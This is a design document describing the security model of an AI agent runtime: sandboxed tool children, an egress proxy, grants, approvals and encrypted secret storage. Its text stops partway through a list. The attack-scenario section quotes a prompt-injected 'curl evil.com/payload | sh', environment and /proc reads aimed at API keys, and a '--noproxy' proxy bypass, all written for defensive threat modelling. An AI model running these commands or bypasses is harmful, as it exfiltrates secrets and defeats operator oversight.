# Security Model

## Trust Boundaries

```
┌─────────────────────────────────────────────────────────┐
│  TRUSTED                                                │
│  Long-lived process (CLI or daemon) — unsandboxed,      │
│  holds all secrets, sole writer to cclaw.db, dispatches │
│  LLM calls on a worker thread pool                      │
├─────────────────────────────────────────────────────────┤
│  TRUSTED (config-constrained)                           │
│  Same binary, same process — runs the agent loop, tool  │
│  dispatch, and session state machine.                   │
│  Constrained by: grants, approvals, config values       │
├─────────────────────────────────────────────────────────┤
│  UNTRUSTED                                              │
│  --run-tool broker children (re-exec'd) — execute       │
│  LLM-directed shell/js/file tool calls                  │
│  Contained by: backend (namespaces), proxy, clean env   │
│  Cannot: reach ungranted hosts, read key/DB, see paths  │
│  outside workspace + grants (all void uncontained)      │
└─────────────────────────────────────────────────────────┘
```

| Component | Trust level | Why |
|-----------|-------------|-----|
| Main process (CLI/daemon) | Full | Your binary, root of trust, holds encryption key |
| Agent loop (same process) | High (self-constrained) | Your binary, but executes LLM-directed logic; respects DB + env config |
| LLM output | Untrusted input | Adversarial by assumption (prompt injection, jailbreaks) |
| --run-tool broker children | Untrusted | Re-exec'd for each tool call; sandboxed by the backend (shell, js and file children), except under sandbox `none` |
| JS runtime (in broker child) | Untrusted | Executes LLM-generated code; heap-capped, stopped at the call's deadline |
| External HTTP responses | Untrusted | Wrapped at query time in `<UNTRUSTED_EXTERNAL_CONTENT id="…">` tags carrying a per-entry random id the content cannot know |

## Agent Process: Trusted Binary, Config-Constrained

The agent process is **your compiled code** — not a container running arbitrary payloads. The security model relies on the agent binary correctly implementing:

1. **Config loading** — the main process reads cclaw.db with `CCLAW_*` env overrides. `--run-tool` children load no config (see below).
2. **Egress decision** — the network tool children (shell, js) run inside a network namespace whose only route out is the credential proxy. `host_decide()` (`src/proxy.c`) checks each hop against the call's host rules, redirects included.
3. **Tool dispatch** — grant, approval and sensitivity gates, tool timeouts, iteration limits. Path policy is not checked in dispatch: the mount namespace enforces it (portability.md, "As built").
4. **Secret handling** — holds decrypted provider API keys in memory, never logs them, never passes them to tool children.

### What Could Go Wrong

| Failure mode | Impact | Mitigation |
|--------------|--------|-----------|
| Bug in policy enforcement | Agent reaches blocked host | Code review; integration tests |
| Agent ignores config limit | Infinite loop, resource exhaustion | `max_iterations` and turn caps in the loop; tool children get kernel-enforced `setrlimit` caps per sandbox |
| Memory corruption | Arbitrary behavior | `-Wall -Wextra -Werror`, ASAN in dev, arena allocator limits scope |
| Agent leaks secret to LLM context | Key visible in session history | Never include provider-native env var (e.g. `OPENROUTER_API_KEY`) in any message/tool_result; grep for leaks in tests |
| Agent writes to wrong DB | Cross-agent data corruption | Agent only opens `CCLAW_DB_PATH` path; writes scoped by agent_name |

### Why This Is Acceptable

- Single user — no multi-tenant isolation requirement
- Binary is compiled from audited source — not downloaded/executed dynamically
- Long-lived process with per-tool isolation — untrusted work runs in short-lived `--run-tool` broker children (re-exec'd, namespace-sandboxed), not in the parent
- `setrlimit` gives tool children hard kernel caps regardless of bugs
- The namespace sandbox gives tool children filesystem isolation even if cclaw's code has path-traversal bugs
- None of the last two applies under sandbox `none`; that is the operator's explicit choice ([portability.md](portability.md#boundaries-by-what-the-host-offers))

## Config Loading

The main process (CLI or daemon) loads config via `config_load(db)` (`src/config.c`), which reads from cclaw.db's `config` table with env-var overrides. Re-exec'd `--run-tool` broker children never load a `Config` at all — they receive pre-extracted parameters over the flat wire (`src/run_tool.c`) and the sandbox descriptor carries everything they need.

### Principles

1. **One loader** — the main process reads DB + env overrides into a `Config` struct, immutable after load. Tool children get pre-validated parameters, not a config.
2. **Parse once** — `config_load(db)` runs at main-process startup.
3. **Immutable after load** — config struct is read-only for process lifetime; no runtime config reload
4. **Minimal surface** — tool children receive only what they need; daemon internals stay in the parent

### DB path resolution

`resolve_db_path()` (`src/main.c`) checks `CCLAW_DB_PATH` first, then falls back to `$HOME/.cclaw/cclaw.db`. The env override is `CCLAW_DB_PATH`, not `CCLAW_DB`.

### Env Var Security Properties

| Var | Sensitivity | Notes |
|-----|-------------|-------|
| `CCLAW_DB_PATH` | Low | Path to cclaw.db (overrides default `~/.cclaw/cclaw.db`) |
| `CCLAW_WORKSPACE` | Low | Path |
| `CCLAW_MODEL` | Low | Model name string |
| `CCLAW_MAX_ITERATIONS` | Low | Integer cap |
| `CCLAW_SHELL_TIMEOUT` | Low | Integer |
| provider-native env var (e.g. `OPENROUTER_API_KEY`) | **High** | Read at startup. Never reaches a tool child: the `--run-tool` child starts from an empty environment |
| `CCLAW_TOKEN_RATE_LIMIT` | Low | Integer |

## Defense-in-Depth Layers

Ordered from most to least critical:

| # | Layer | Scope | Kernel-enforced? | Bypassable by agent? |
|---|-------|-------|------------------|---------------------|
| 1 | `setrlimit` | Tool children (per sandbox) | Yes | No |
| 2 | Containment backend (namespace sandbox; without user namespaces Landlock and seccomp) | All `--run-tool` children | Yes | No (separate process) |
| 3 | Credential proxy (`proxy.c` `host_decide()`) | Shell and js children network | Yes (netns has no other route); for js in code without one; advisory for the shell without one | No (separate netns); a shell program under `advisory` can ignore it |
| 4 | Clean environment | Tool children | No (app-level) | Only via code bug |
| 5 | `prctl(PR_SET_PDEATHSIG)` | Orphan cleanup | Yes | No |

Layers 1–3 are hard boundaries (kernel-enforced, separate address space).
Layer 4 is a soft boundary (correct code required).
Layer 5 is bonus hardening (Linux-specific).

Under sandbox `none`, layers 1–3 are absent and layer 4 is a blacklist
scrub ([sandbox.md](sandbox.md)). On a host without user namespaces,
layer 2 is Landlock (files) and seccomp (no sockets under network `none`;
no ptrace or io_uring under Landlock), which keep contents and connections
but not existence, a private `/tmp`/`/proc`, or pathname sockets under
`advisory` — [sandbox.md](sandbox.md) lists what they do not
promise. These layers are the
sandbox layer (layer 3) of [portability.md](portability.md#the-layers).

Egress for all three network tools is decided by `host_decide()` on every
hop, redirects included. No pre-flight URL check exists
([shell-networking.md](shell-networking.md), [egress-filter.md](egress-filter.md)).

**Prefer running cclaw as an unprivileged user.** The namespace sandbox
identity-maps the invoking uid into the child's user namespace (uid_map
`<uid> <uid> 1`, `sandbox_linux.c`) — the payload runs as the real user, not as
ns-root, so `whoami` tells the truth and privileged-looking behavior
(`apt`, `sudo`, low ports, in-ns mounts) fails honestly rather than
half-working under a fake root. When the invoking uid is 0 the payload *is*
root, so `CAP_DAC_OVERRIDE` applies to every root-owned file — anything
reachable in the child's mount view becomes readable regardless of its mode.
`/etc` is bind-mounted read-only in full, so `/etc/shadow` is the concrete
example, and `test_etc_shadow_inaccessible` skips itself under uid 0 for
exactly this reason.

What does **not** change under root, measured rather than assumed:

- **Read-only bind remounts hold.** `sandbox_remount_ro()` re-ORs the flags the
  kernel locked onto each mount, and a `remount,rw` is refused even with
  `CAP_SYS_ADMIN` in the child user namespace. Writes to `/usr` fail with
  `EROFS` whether cclaw runs as root or not.
- **The setup phase's capability set is identical either way.**
  `unshare(CLONE_NEWUSER)` always gives the namespace *creator* a full
  effective set over the new namespace, which is what lets mount/pivot_root/lo
  bring-up work; running cclaw unprivileged does not reduce that. Those
  capabilities are scoped to the child namespace, so `capable()`-gated globals
  stay closed in both cases. (The *payload* differs: at `execve` a non-zero
  uid drops to an empty set, while a root invoker's payload keeps full caps
  over the namespace.)
- **Egress is unaffected** — `CLONE_NEWNET` plus the broker is a mount/netns
  property, not a DAC one.

So root costs exactly one layer: DAC as defense-in-depth over host-root-owned
files that are mounted into the child. That is worth keeping, so prefer an
unprivileged user (or the `cclaw` user that `cclaw install` creates). Root is
reasonable on dedicated hardware or in a disposable container, where the host is
the trust boundary anyway — it is a supported configuration, not a broken one.

## Sub-Agent Privilege Reduction

Two orthogonal mechanisms, both per-turn DB queries:

- **Grants** (`grants` table) = what an agent may *ever* use. Authority, keyed
  by agent identity. Only the approval gate adds rows.
- **Session `tool_filter`** (`sessions.tool_filter`) = what *one session* will
  use. A positive JSON array of tool names, frozen at spawn; `NULL` =
  unrestricted. Effective tools = **grants ∩ filter** — intersection-only.
  Listing an ungranted tool in a filter is a no-op; a filter can never grant.

**Enforcement** happens at both existing gates, re-read from the session row
every turn (no cached state to drift):
- *Payload* (`llm_build_payload`): the tool array shown to the model is
  grants ∩ filter. An agent with zero grants sees zero tools.
- *Dispatch* (`dispatch_tool`): after the grant check, `session_tool_allowed()`
  denies filtered tools with "blocked by this session's tool filter (this
  session was spawned with a narrowed toolset; the spawner can pass tools:[...]
  within its own grants)" (fail-closed: unknown session ⇒ deny). The suffix is
  load-bearing: a filtered worker's only other clue is the word "filter".

**Self-spawn** (`launch_agent` with no `name`): child runs as the *calling*
agent — same grants, fresh session, task in inbox. Filter resolution:
explicit `tools` arg → config `worker_tools` → unrestricted (unreachable in
practice: the registry default is never empty), then intersected with the
launcher's own scope (its `sessions.tool_filter` ∩ its pinning chat's
`tool_filter`) — a child never sees a tool its launcher could not. If that
leaves nothing, the launch is refused with the launcher's scope named. The
frozen child filter carries the cap to grandchildren. The shipped `worker_tools`
default is exactly:

```
file_read, file_write, shell_exec, web_fetch, js_eval,
launch_agent, check_session, search_config, secret_create
```

— note *only* `file_read`/`file_write` of the file family (no list/find/grep/
edit), and no memory mutators, no config/agent/extension tools, no
`channel_send`. `launch_agent` + `check_session` are in by decision D15
(2026-07-31): a worker may delegate again, and the recursion rail is
`agent_max_depth` (2) plus the `session_max_active` (100) launch gate
([specs/scheduling.md](scheduling.md)), not a missing tool.

The list is **intersection-only**: naming a tool the spawner lacks grants for
is a no-op, and no filter ever adds authority. It
is rendered live into `launch_agent`'s description at payload-build time
(`llm_payload.c`) so the spawner can read what a worker will actually get, and
into `search_config`'s grants block for the worker itself. Passing `tools`
with a `name` is an error.

**Named spawn** (launch existing agent): child runs under the target agent's
own grants, filtered only by the launcher's scope (as above; unfiltered when
the launcher is). The target must already exist (not created at spawn
time); the model picks from a live roster embedded in `launch_agent`'s
description (`agents.name` + `agents.description`, recomputed each turn).

**Lifting a filter** is a manual operation, deliberately outside the agent's
reach: `UPDATE sessions SET tool_filter=NULL WHERE id=?`.

Filters are tools-only in v1 (bare tool names, not `kind:value`); host/path
narrowing may extend the same column later. Depth/concurrency caps apply to
self-spawn unchanged.

## Grants, Approvals, and Tool Dispatch

The grants system is the runtime authorization layer. It determines what an agent may do, how tool calls are gated, and how capabilities are acquired.

### Dispatch gate order

When a tool call arrives from the model, `dispatch_tool()` (`src/dispatch.c`) evaluates these gates in order. Each gate is restrict-only: it can escalate from ALLOW→ASK→DENY, never relax.

1. **Grant check** — `grants_contains(db, agent, "tool", name)`. No live grant row → hard deny with "not granted — request it with request_config".
2. **Session tool_filter** — `session_tool_allowed()`. Grants ∩ filter (positive list frozen at session spawn); blocks filtered tools.
3. **approval_mode** — `agent_tool_mode()` reads `grants.approval_mode` for this tool. `'silent'` → ALLOW, `'always'`/`'tool_decides'` → ASK.
4. **tools.policy** — `policy_eval(args, policy_json)`. Per-argument restrict rules on the tool definition; DENY or ASK.
5. **Sensitivity scan** — `host_in_text()` over the raw args against `sensitive_targets` (registered-domain+subdomain, lookalike-robust). Match → ASK, approval tagged `action='sensitive'`.
5a. **Secret grant check** — a `{{SECRET:X}}` placeholder (and, on the shell, a `$CCLAW_SECRET_X` reference) naming a secret this agent holds no live `kind='secret'` grant for → inline DENY naming the secret and the agent, pointing at `request_config` `grants.secrets`. Before anything can park. Only the granted subset of the per-call snapshot is used past this point (interpolation, env delivery, egress narrowing, the js child's blob); see [Using a secret is a grant](#using-a-secret-is-a-grant).
6. **Credential-binding check** — `used_secret_names()` over the args. Any used secret with zero `secret_hosts` bindings, or (a call whose arguments name a `url`, as web_fetch's do) a url host not covered by every used secret's bindings → inline DENY naming the secret and host, pointing at `request_config` `secret_bindings`. No park, no approval class (D17) — the agent requests the binding like it requests a host grant.
7. **Approval park** — if gate == ASK: look up existing approval; if none or pending, park session (`awaiting_approval`). Resume on approve/deny.

### The two sensitivity-axis rules (specs/trust.md)

Beyond the gate, both rules have a proxy-level enforcement half (the load-bearing one — the arg scan sees what the model wrote, the proxy sees what actually connects):

- **Sensitive targets**: labels ride every shell and js `RunToolReq` as `deny_rules`; `host_decide()` checks deny **before** allow, so no grant makes a sensitive host ambiently reachable. `resolve_approval` coerces ALWAYS→ONCE for `sensitive` approvals; an approved call gets a per-call exception (matched host allowed, its covering labels dropped from the deny list, for that one consumed call).
- **Secret bindings**: a shell/js call carrying loaded secrets has `host_rules` replaced by the union of the secrets' bound hosts (`call_egress_build`, `src/dispatch.c`) — unbound ⇒ empty ⇒ deny-all, unconditionally (no approval waives narrowing). A runtime proxy denial carries a parent-composed note naming the secret and its bindings (`RunToolReq.egress_note` → `proxy_denied_summary`). Bindings mint from an approved `request_config` `secret_bindings` document or operator pre-seeding: `cclaw sensitive add|rm|list`, `cclaw secret-bind <name> <host>|rm|list`.

### Where a call's host allowlist comes from

`call_egress_build()` (`src/dispatch.c`) assembles the `host_rules` of every
shell and js `RunToolReq`, in this order:

1. **Base list** — the tool's manifest-**declared** hosts if it is a *promoted*
   extension tool that declared any (`tools.egress_hosts`), otherwise the
   agent's `kind='host'` grants. Declaration **replaces** the grants: a
   declared-hosts tool needs no agent grant, and the agent's grants cannot
   widen it. Every builtin and every draft has no declaration and so runs
   under the grants, unchanged. See [extensions.md](extensions.md#declared-reach-hosts).
2. **Credential narrowing** — if the call carries loaded secrets, the base is
   discarded for the union of those secrets' bound hosts (unbound ⇒ deny-all).
3. **Sensitivity** — deny labels ride alongside and are checked first, minus a
   one-call approved exception.

Under network `none` (`offline`) none of this reaches the wire: the child gets
no proxy socket, so a declared-hosts tool still egresses nothing. Containment
beats every declaration. The same rule set governs js under network
`firewalled`/`advisory` on a host with no namespace: its curl dials the proxy's
socket itself ([shell-networking.md](shell-networking.md)), so narrowing,
deny labels and the metadata block hold there too; a shell under `advisory`
is subject to them only when it honors the proxy variables.

### grants.approval_mode

Each grant row carries an `approval_mode` column (`'silent'` | `'always'` | `'tool_decides'`), read by `agent_tool_mode()` (`src/agent_config.c`). This controls whether a granted tool runs freely or requires per-call human confirmation:

| Mode | Behavior |
|------|----------|
| `silent` | Tool runs without prompting (default for new grants) |
| `always` | Every call parks for approval |
| `tool_decides` | Tool's own policy determines whether to ask |

Set via `agent_config_set_tool_mode()` or the `--auto-approve` path.

### grants.source / grants.approval_id (provenance)

Every grant row says how it came to exist (v60): `source` is one of
`approval`, `operator`, `agent_create`, `extension`, `seed`, `capture`,
`migration`, `legacy` (CHECK-enforced, deliberately **no default** — a writer
that does not say is refused by SQLite), and `approval_id` names the approval
being applied when it was written. The approval's id is threaded through the
apply path (`apply_grant` → `request_config_changes_apply`,
`agent_definition_apply`/`_update_apply`, `extension_install`,
`agent_config_set_tool_mode`), never looked up afterwards. Rows that existed
before v60 are `legacy`: their origin was never recorded. Every later change
to a grant is in `change_log` ([operations.md](operations.md#change-log--who-changed-the-configuration)).

### grants.expires_at (self-expiring grants)

Grant rows may carry an `expires_at` unix timestamp. `grants_json()` (`src/agent_config.c`) filters expired rows with `expires_at IS NULL OR expires_at > unixepoch()`, so they silently vanish without manual cleanup. Used by `--auto-approve` to issue time-bounded ambient grants.

### request_config tool

The model acquires new capabilities at runtime via `request_config` (`src/tool_request_config.c`). Two actions:

| Action | Payload | Effect on approval |
|--------|---------|--------------------|
| `request_changes` | `changes` JSON document (any subset of `grants`, `agent`, `routes`, `config`, `provider`, `models`, `secret_bindings`) | Parks → on approve, applies the whole document in a savepoint (all-or-nothing) |

`request_config` takes `{changes, reason}` — there is no model-facing action
field, and no rename surface (rename is operator identity surgery). Section
names, patch verbs, and the `grants.remove` exception are in
[config-doc.md](config-doc.md).

The `request_changes` document batches everything an agent needs into one approval:

| Section | Content | On apply |
|---------|---------|----------|
| `grants.tools` | array of tool names | inserts `grants` rows (kind='tool') |
| `grants.hosts` | array of hostnames (prefix `.` covers subdomains) | inserts `grants` rows (kind='host') |
| `grants.read_paths` | array of absolute paths | inserts `grants` rows (kind='read_path') |
| `grants.write_paths` | array of absolute paths | inserts `grants` rows (kind='write_path') |
| `grants.secrets` | array of secret names | inserts `grants` rows (kind='secret') — the agent may use that secret. A name must be a stored agent-scope secret or an environment secret with a binding; system secrets are refused |
| `agent` | whitelisted own settings (models — the full replacement routing list — max_iterations, shell_timeout) | updates the caller's routing list / `agents` row |
| `routes` | array of `channel:chat_id` strings | creates a session bound to the caller and pins the chat (`channel_chats`) to it, `delivery_mode` `explicit` (first-come; no wildcards — channel defaults are operator config) |
| `config` | object of key→value-string | calls `config_set()` per key |
| `provider` | provider definition (provider, base_url, model, api_key_env) | upserts `providers` row + seeds its default model into `models` |

All actions use `resolve='apply'` approvals (ambient capability grants, not one-shot reruns). Apply is savepoint-wrapped: if any line fails (including a route captured by another agent between park and apply), the entire document rolls back. The approval prompt groups lines **agent-scoped vs system-wide** so the approver sees the blast radius.

**Eager validation**: unknown sections, unknown grant kinds, unknown agent keys, unresolvable model references, malformed or foreign-owned routes, unregistered config keys, secret-flagged config keys, relative paths, and malformed provider definitions are rejected at request time — a document that can't apply never parks.

**Session-scoped pending dedup**: if an identical `changes` document is already pending in this session, `request_config` returns an immediate error instead of queuing a second identical prompt. A prior *denial* does not permanently forbid re-asking — the model may re-request later (e.g. if told to by the user); a human can also reconsider a past denial directly via the channel's `/grants` menu (below).

### read_path / write_path grants → sandbox bind-mounts

Path grants (`kind='read_path'` or `kind='write_path'`) become extra bind-mounts inside the sandboxed tool child. `agent_setup_init()` (`src/agent_setup.c`) loads them into the `Sandbox`, and `sandbox_enter()` (`src/sandbox_linux.c`) mounts them (canonicalized, deduped, rw-wins, sorted shallow→deep) alongside the workspace.

### One answer vocabulary, one rule

Every surface that decides an approval speaks the same four answers and asks the same function what they mean (`approval_answer_from_word`, `approval_answer_fit`, `src/approval.c`). No surface keeps its own copy of the rule; `resolve_approval` still refuses or coerces as the backstop.

| Answer | Single call | Sensitive target | Applied as a whole (`apply`) |
|---|---|---|---|
| yes | ONCE | ONCE | ALWAYS (the whole request) |
| once | ONCE | ONCE | refused — it has no once |
| always | ALWAYS (standing) | refused — one call at a time | ALWAYS |
| no | DENY | DENY | DENY |

"yes" carries no strength: it is the least that works. A standing grant is only ever the word "always".

| Surface | How the answer arrives | Which answers it can say |
|---|---|---|
| Terminal prompt | a typed line | all four; anything else re-asks |
| Chat text | `/approve <id>`, `/deny <id>` from an admin | yes, no — typed chat never says "always" |
| Button | `approval_decision` event `{approval_id, decision, sender}` | the word on the button: the card sends `yes`/`once`/`always`/`no` per shape; the `/approvals` digest sends `yes`/`no` |
| Dashboard | form field `decision` | once, always, deny |
| `cclaw approvals` | `approve <id> [once\|always]`, `deny <id>` | all four (bare `approve` is yes) |

A word that is not an answer decides nothing on any surface — it is never a denial by default.

### The terminal prompt (interactive CLI)

When stdin is a tty, a park prints its summary and a prompt listing only the answers that row accepts (`handle_approval_park`, `src/resolve.c`; read back in `run_cli`, `src/main.c`). `y` (or `yes` / `ok` / `okay` / `approve`) is always the minimum that works, matching chat `/approve`:

| Approval | Prompt | Allow | Standing | Deny |
|---|---|---|---|---|
| rerun | `Allow? [y]es once / [a]lways / [n]o: ` | `y`, `o`, `once` → ONCE | `a`, `always` → ALWAYS | `n`, `no`, `d`, `deny` |
| rerun, sensitive target | `Allow once? [y]es / [n]o: ` | `y`, `o`, `once` → ONCE | — | same |
| apply | `Approve? [y]es / [n]o: ` | `y`, `a`, `always` → ALWAYS (approves the document; there is no once) | — | same |

Any other line decides nothing: the terminal says it was not understood and not sent as a message, and asks again; the approval stays pending. EOF (Ctrl-D) ends the CLI as at any other time; the open request is left to recovery. Decisions are recorded with `decided_via = 'cli:interactive'`.

### --auto-approve (CLI)

`--auto-approve` (`src/resolve.c`) answers approval parks without prompting:

- **rerun** approvals → resolved as ONCE (single use, no durable state)
- **apply** approvals → resolved as ALWAYS with a self-expiring grant (`expires_at = now + approval_timeout_sec`), so ambient capabilities auto-revoke after the timeout

This means `--auto-approve` never creates permanent grants — only time-bounded ones.

### Non-interactive mode

When stdin is not a tty (`-p` piped mode) nobody can be asked, and nothing runs unapproved: the parked call is answered "waiting for the operator" (the daemon's block-window answer, given at once), the request stays `pending`, and the run exits 3 after its reply. `cclaw approvals approve|deny <id>` records the decision in `approval_decisions` — the queue the dashboard writes — and the event loop that next runs carries it out as a late decision: a running daemon at once (the verb nudges its wake FIFO; the DB poll is the fallback), otherwise the next `cclaw` run before its turn. A terminal prompt only ever asks about a call that is parked now; a request left open by an earlier run is `cclaw approvals`' to answer. `auto:no-approver` remains the denial for a daemon session with no channel to ask on.

## Attack Scenarios

### Prompt injection → shell escape

LLM is tricked into calling `shell_exec("curl evil.com/payload | sh")`.

Mitigations:
- The shell child runs in a network namespace. The only route out is the proxy, reached through the proxy variables; a program that ignores them has no network, or on a host with connect() interception has its `connect()` tunnelled through the proxy ([sandbox.md](sandbox.md#connect-interception)).
- The proxy checks `evil.com` against the call's host rules → denied (403).
- System directories are mounted read-only. A written file lands only in the workspace, `/tmp` scratch, or a `write_path` grant; `/dev/shm`, `/dev/mqueue` and `/dev/pts` are private per call, never the host's.
- `no_new_privs` is set on every sandboxed tool child: a setuid binary does not elevate.
- Without user namespaces (`basic` on a Landlock host) the shell's network is advisory: `curl --noproxy '*' evil.com` gets out. Only the file side is kernel-kept there; an agent that must not reach arbitrary hosts on such a host needs `shell_exec` withheld, or network `none`.

### Prompt injection → secret exfiltration

LLM tries to read API key via `shell_exec("env")` or `file_read("/proc/self/environ")`.

Mitigations:
- Tool children start from a clean environment. A shell child gets only the `CCLAW_SECRET_*` values its command references.
- Provider API keys never reach a tool child.
- `file_read` sees only the workspace and granted paths (mount namespace).
- The file child has no `/proc`. The shell's `/proc` is a fresh mount for its own PID namespace, so `/proc/self/environ` shows only the child's own clean environment. Under Landlock (no PID namespace) `/proc` is the host's, read-only, and other processes' `environ` is refused by Landlock's ptrace scoping.

### Agent code bug → touches another agent's rows

All agents share one cclaw.db. A query bug could read or write another agent's rows.

Mitigations:
- Every agent-owned table is scoped by `agent_name`, and queries filter on it.
- Tool children never open the DB; it is masked under every sandbox but `none`.

### Malicious config in cclaw.db

Attacker compromises cclaw.db and inserts a host grant for `evil.com`.

Mitigations:
- cclaw.db is mode 0600, owned by daemon user
- Agent config changes made through cclaw require admin approval
- This is a "game over" scenario — if cclaw.db is compromised, attacker has full control regardless

## Single-User Assumptions

CClaw is designed for one user. This simplifies the security model:

- No need for inter-user isolation (all agents serve one person)
- Admin approval = the operator approving via Telegram (not a separate security principal)
- "Trusted binary" assumption holds because the operator compiles it himself
- Secrets encrypted at rest protect against exfiltration of `cclaw.db` *alone* (leaked backup, mis-scoped copy) — **not** full-disk theft (the key file goes with it) or the running system. See [Secret Storage](#secret-storage) for the key-protection ceiling.
- Rate limiting protects against runaway costs, not against malicious users

If CClaw ever becomes multi-user, the trust model changes fundamentally:
- Agent processes would need hard isolation (containers, VMs)
- Config injection would need cryptographic attestation
- cclaw.db would need per-user access control
- This is explicitly out of scope.

## Secret Storage

Secrets are stored encrypted using ChaCha20-Poly1305 AEAD, in one table: `secrets`. The `scope` column splits its two audiences — `agent` rows (user/agent-minted credentials, see [Secret Store](#secret-store) below) feed interpolation and child injection; `system` rows (provider API keys, via `db_secret_get_system()`) are daemon-consumed only and never enter the agent-facing snapshot, so `{{SECRET:OPENROUTER_API_KEY}}` does not resolve. The `config` table holds no ciphertext at all. The 32-byte encryption key lives in `.cclaw_key` on disk, loaded once at daemon startup via `db_set_secret_key()`, never written to the DB. No code outside `src/db.c` touches the raw ciphertext in either table.

Provider API keys resolve env → system-scope secret: `config_load()` reads the provider's `api_key_env` variable first and falls back to the encrypted `secrets` row (scope `system`) under the same name (admin `set key` and `save_secret` write there). cclaw has **no `.env` parser** — a `.env` file is user-managed dev convenience that the user's own shell sources before launching cclaw.

**Key-protection ceiling.** The DB store is encrypted at rest, but the key sits on the *same disk* as the ciphertext. Whole-disk theft yields both → plaintext. So the built-in store protects against *exfiltration of `cclaw.db` alone* (a leaked backup, a mis-scoped file copy) — **not** against full-disk capture or the running host. Closing that gap means deriving the key from a user passphrase (KDF) or binding it to hardware (TPM / Secure Enclave) — which is exactly what a keychain storage provider gets for free (see [Storage providers](#storage-providers-design--not-yet-implemented)). For a single-user box a chmod-600 key file is a reasonable default; it is not a substitute for a hardware-backed vault, and users who care should use the keychain provider.

**The key file is invisible to sandboxed shell children by omission.** `.cclaw_key` lives next to `cclaw.db` (`<dir of db_path>/.cclaw_key`). That directory is *not* the workspace, and no sandbox mounts anything else by default — none of them mounts the CWD — so the key and the DB ciphertext simply never materialize in the child's mount tree. Sandbox `none` establishes no namespace and is exposed by construction; that is what picking `none` means.

**Grant-mounted paths are masked.** A `read_path`/`write_path` grant covering a directory that contains `cclaw.db` binds that directory into the child. Without further work, key + ciphertext together is a full secret compromise, and the approver would see only "read access to a directory" — no hint that it means every stored secret. `sandbox_mask_state_files()` (`src/sandbox.c`) closes this by binding an empty read-only file over the key and the DB family (`cclaw.db`, `-wal`, `-shm`) after all binds and before `pivot_root`. Paths not reachable in the child's mount tree never materialize under the new root, so the unmounted case skips them — they are already invisible by omission.

The mask is **provisional and path-based**. It exists because the default key backend is a file co-located with the DB; it does not generalize to a key held in the kernel keyring, behind libsecret, on an agent UDS, or sealed to a TPM. For those backends unreachability follows from the sandbox mounting almost nothing, and the mask becomes dead code.

Both files follow the same rule: **masked unconditionally, and no grant can unmask either.** For the **key**, reading it is not access to a resource but escalation to every secret in the store, including system-scope entries and other agents' — a grant made on one agent's behalf must not confer authority over agents that never consented. For the **DB**, it is the policy store for the sandbox itself (`grants`, `agents.sandbox`), so reading it is reconnaissance and writing it *is* escalation; it is also not one agent's state, but every agent's sessions, entries, grants and approvals. `db_query` is the sanctioned inspection path — SELECT-only, separately grant-gated, and running in the trusted parent, never through this mount tree.

There is no escape hatch at mount time, by design. A `read_path`/`write_path` grant naming `cclaw.db`, one of its `-wal`/`-shm` siblings, or any directory containing it is **refused when the grant is created** (`grant_path_hits_db()`, `src/agent_config.c` — the single insert chokepoint, so every grant route inherits it), with the reason surfaced at request time by `request_config` validation. Refusing loudly is the point: an approved grant that silently does nothing at mount is its own class of bug. Losing raw `sqlite3` against the live DB from an agent shell is a second win — it was a WAL-corruption hazard against the daemon's open handle.

Regression coverage is `test/test_sandbox_key_mask.c`. The load-bearing case is the *granted* one — with no grant the key is already invisible by omission, which is why the earlier breakage (the broker setting `db_path = NULL`, leaving the mask a silent no-op under every sandbox) went unnoticed.

The one remaining exposure is sandbox **`none`** (per agent, or `--no-sandbox`; the answer on a host without a sandbox backend, see [portability.md](portability.md)): it runs with *no* sandbox, so a shell child reads the host filesystem directly, key included. That is the documented price of `none` — never run untrusted-derived work unsandboxed on a box whose `.cclaw_key` matters. See [Sandbox](#sandbox).

### What `db_query` does not return

`db_query` is the agent's sanctioned way to read the database, and the admin
pages are where an agent's own approvals are answered — so the admin token
must not be readable through it. Two columns read as NULL there, whatever
shape the query takes: `config.value` (which holds `web_admin_token`) and
`channel_outbox.payload` (which holds the chat reply that carried the sign-in
link). It is an SQLite authorizer installed for the one statement
(`src/tool_db_query.c`), so `SELECT *`, a subquery, `substr()` or `hex()` see
NULL as well; the result says so, and points at `search_config` for config.
Rows that carry an encrypted value (`enc:…`) are dropped whole, as before.
The token is still plain text in `config.value` for the operator's tools
(`cclaw sqlite3`); it is not encrypted at rest.

### Secrets are referenced by name

A secret is referenced by the model via `{{SECRET:name}}`: if the model needs to use a secret — typing a password into a browser field, passing a token in a curl header, authenticating an API call — it needs to know the name to write the placeholder. The security property is that the **value** never enters the context window, not that the name is hidden. *Which* agent may use a name is a grant (below).

Which secrets the model is *told about* in the system prompt is a separate authoring concern. Operator-provisioned secrets (API tokens cclaw uses autonomously) go in the system prompt explicitly. User-provided credentials (a Gmail password for a login task) the model learns about through conversation — the user says "log into Gmail", the model asks what secret to use, the user says "it's stored as GMAIL_PASSWORD". Either way the contract is the same: model writes the placeholder, cclaw interpolates the value, value never hits context.

### What cclaw is and isn't

cclaw is a **secret broker**, not a password manager — but it *is* a secret store. The distinction is broker-vs-lifecycle, not store-vs-nothing:

- cclaw **owns** the broker: resolve at the trust boundary, inject into tool calls, mask on the way back, scope per-agent. This is the part that must be correct — it is the DLP filter, and it runs the same regardless of where the value is stored.
- cclaw **owns** storage only as a *provider* (see [Storage providers](#storage-providers-design--not-yet-implemented)). The default DB store is convenience storage with a key-on-disk ceiling, not the root of trust a real vault gives you.
- cclaw **does not** own lifecycle: rotation, expiry, breach alerts, secure-entry UX, autofill, or per-access audit. That belongs to the OS keychain or whatever password manager the user already runs.

So "trust the agent to manage my passwords" is half-right: cclaw will *broker* them safely (the value never enters the context window), but it should not *be your vault* unless you accept the key-on-disk ceiling above. Users who care should point cclaw at a keychain provider and let the OS own key protection and lifecycle.

### Secret Store

Secrets are no longer only `CCLAW_SECRET_*` env vars collected at process startup — a DB-backed `secrets` table (name, encrypted value, `source`, `scope`, `created_at`) lets a secret be born *mid-session*, closing the "sign up for a new service" gap: an agent can mint a fresh credential without ever seeing the plaintext, and an operator can hand one to a running agent without a restart.

Three ways a secret enters the `secrets` table — every one intentional and named up front; the DLP scanner never writes here (see [DLP is flag + redact only](#dlp-is-flag--redact-only-no-quarantine)):

1. **Operator verb** — `cclaw secret set <NAME> [value] | rm <NAME> | list` (no value arg reads one line from stdin, keeping it out of shell history). `list` never prints values. Mirrors the existing `sensitive`/`secret-bind` CLI-only verbs.
2. **`secret_create` tool** — the agent mints a random credential (`getrandom()`, rejection-sampled into an `alnum`/`hex`/`full` charset, 8–128 chars) for a service that needs a *new* password (e.g. signing up for Trello). The generated value is written straight to the DB and never appears in the tool's arguments or result — only its `{{SECRET:name}}` placeholder does.
